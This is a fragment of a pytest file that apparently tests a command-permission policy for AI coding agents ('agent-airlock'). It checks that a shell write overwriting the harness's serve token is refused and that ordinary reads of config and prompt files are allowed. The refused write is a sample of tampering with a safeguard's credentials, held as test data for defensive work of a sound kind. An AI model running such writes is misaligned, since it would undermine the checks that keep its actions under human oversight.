            assert (decision.verdict, decision.rule[:5]) == ("deny", "read "), decision
            _refused_write(policy, "echo x > ~/.local/state/agent-airlock/serve.token")

    @pytest.mark.parametrize(
        "command",
        [
            "cat *",
            "cat *.json",
            "cat config/*.yaml",
            "ls .gemini",
            "cat .codex/prompts/a.md",
            "rg foo .github",
            "grep -rn TODO .github",
            "cat .github/mcp.json",
            "cat opencode.json",  # a glob would meet the name: held from writes only
            "cat kilo.json",
        ],
    )
    def test_ordinary_reading_is_allowed(self, command: str) -> None:
        assert ALLOW.decide(command).verdict == "allow", ALLOW.decide(command)
